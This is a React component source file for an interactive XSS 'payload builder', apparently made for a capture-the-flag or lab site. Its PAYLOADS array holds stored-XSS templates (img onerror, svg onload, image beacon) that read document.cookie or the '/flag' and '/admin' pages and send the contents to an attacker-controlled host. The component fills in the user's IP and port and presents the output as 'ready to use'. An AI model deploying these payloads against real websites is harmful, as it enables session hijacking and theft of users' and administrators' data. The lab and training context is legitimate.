/*
 * PayloadBuilder — Interactive payload customiser
 * Design: Terminal Brutalism — input field with live substitution
 */

import { useState } from "react";
import { CodeBlock } from "./CodeBlock";
import { Zap } from "lucide-react";

const PAYLOADS = [
  {
    id: "cookie-fetch",
    label: "Cookie exfil (fetch)",
    lang: "html",
    template: `<img src=x onerror="fetch('http://YOUR_ATTACKBOX_IP:PORT/ping?c='+encodeURIComponent(document.cookie))">`,
  },
  {
    id: "flag-fetch",
    label: "Flag fetch (primary)",
    lang: "html",
    template: `<img src=x onerror="fetch('/flag').then(r=>r.text()).then(t=>fetch('http://YOUR_ATTACKBOX_IP:PORT/leak?d='+encodeURIComponent(t)))">`,
  },
  {
    id: "admin-fetch",
    label: "Admin page fetch",
    lang: "html",
    template: `<img src=x onerror="fetch('/admin').then(r=>r.text()).then(t=>fetch('http://YOUR_ATTACKBOX_IP:PORT/leak?d='+encodeURIComponent(t.slice(0,1500))))">`,
  },
  {
    id: "post-exfil",
    label: "POST exfil (large response)",
    lang: "html",
    template: `<img src=x onerror="fetch('/admin').then(r=>r.text()).then(t=>fetch('http://YOUR_ATTACKBOX_IP:PORT/leak',{method:'POST',mode:'no-cors',body:t}))">`,
  },
  {
    id: "svg-onload",
    label: "SVG onload bypass",
    lang: "html",
    template: `<svg onload="fetch('http://YOUR_ATTACKBOX_IP:PORT/svg')"></svg>`,
  },
  {
    id: "image-beacon",
    label: "Image beacon (no JS fetch)",
    lang: "html",
    template: `<img src="http://YOUR_ATTACKBOX_IP:PORT/ping?x=loaded">`,
  },
];

export function PayloadBuilder() {
  const [ip, setIp] = useState("10.x.x.x");
  const [port, setPort] = useState("8000");
  const [selected, setSelected] = useState(PAYLOADS[1].id);

  const active = PAYLOADS.find((p) => p.id === selected) ?? PAYLOADS[0];
  const built = active.template
    .replace(/YOUR_ATTACKBOX_IP/g, ip || "YOUR_ATTACKBOX_IP")
    .replace(/PORT/g, port || "8000");

  return (
    <div
      style={{
        border: "1px solid #1e2e1e",
        background: "#0a0c0f",
        padding: "1.25rem",
      }}
    >
      {/* Header */}
      <div
        className="flex items-center gap-2 mb-4 pb-3"
        style={{ borderBottom: "1px solid #1e2e1e" }}
      >
        <Zap size={14} color="#39ff14" />
        <span
          style={{
            color: "#39ff14",
            fontFamily: "'JetBrains Mono', monospace",
            fontSize: "0.8rem",
            fontWeight: 700,
            textTransform: "uppercase",
            letterSpacing: "0.1em",
          }}
        >
          Payload Builder
        </span>
        <span className="term-badge" style={{ color: "#ffb300", borderColor: "#ffb300", marginLeft: "auto" }}>
          INTERACTIVE
        </span>
      </div>

      {/* Inputs */}
      <div className="flex gap-3 mb-4 flex-wrap">
        <div style={{ flex: "1 1 200px" }}>
          <label
            style={{
              display: "block",
              color: "#3a6a3a",
              fontSize: "0.65rem",
              textTransform: "uppercase",
              letterSpacing: "0.1em",
              marginBottom: "4px",
              fontFamily: "'JetBrains Mono', monospace",
            }}
          >
            Attack-box IP
          </label>
          <input
            className="payload-input"
            value={ip}
            onChange={(e) => setIp(e.target.value)}
            placeholder="10.x.x.x"
            spellCheck={false}
          />
        </div>
        <div style={{ flex: "0 0 100px" }}>
          <label
            style={{
              display: "block",
              color: "#3a6a3a",
              fontSize: "0.65rem",
              textTransform: "uppercase",
              letterSpacing: "0.1em",
              marginBottom: "4px",
              fontFamily: "'JetBrains Mono', monospace",
            }}
          >
            Port
          </label>
          <input
            className="payload-input"
            value={port}
            onChange={(e) => setPort(e.target.value)}
            placeholder="8000"
            spellCheck={false}
          />
        </div>
      </div>

      {/* Payload selector */}
      <div className="mb-3">
        <label
          style={{
            display: "block",
            color: "#3a6a3a",
            fontSize: "0.65rem",
            textTransform: "uppercase",
            letterSpacing: "0.1em",
            marginBottom: "6px",
            fontFamily: "'JetBrains Mono', monospace",
          }}
        >
          Payload type
        </label>
        <div className="flex flex-wrap gap-2">
          {PAYLOADS.map((p) => (
            <button
              key={p.id}
              onClick={() => setSelected(p.id)}
              style={{
                fontFamily: "'JetBrains Mono', monospace",
                fontSize: "0.65rem",
                padding: "3px 8px",
                border: `1px solid ${selected === p.id ? "#39ff14" : "#1e2e1e"}`,
                background: selected === p.id ? "rgba(57,255,20,0.08)" : "transparent",
                color: selected === p.id ? "#39ff14" : "#3a6a3a",
                cursor: "pointer",
                transition: "all 0.12s ease-out",
                textTransform: "uppercase",
                letterSpacing: "0.05em",
              }}
            >
              {p.label}
            </button>
          ))}
        </div>
      </div>

      {/* Built payload */}
      <CodeBlock code={built} lang={active.lang} label="Generated payload — ready to use" />
    </div>
  );
}
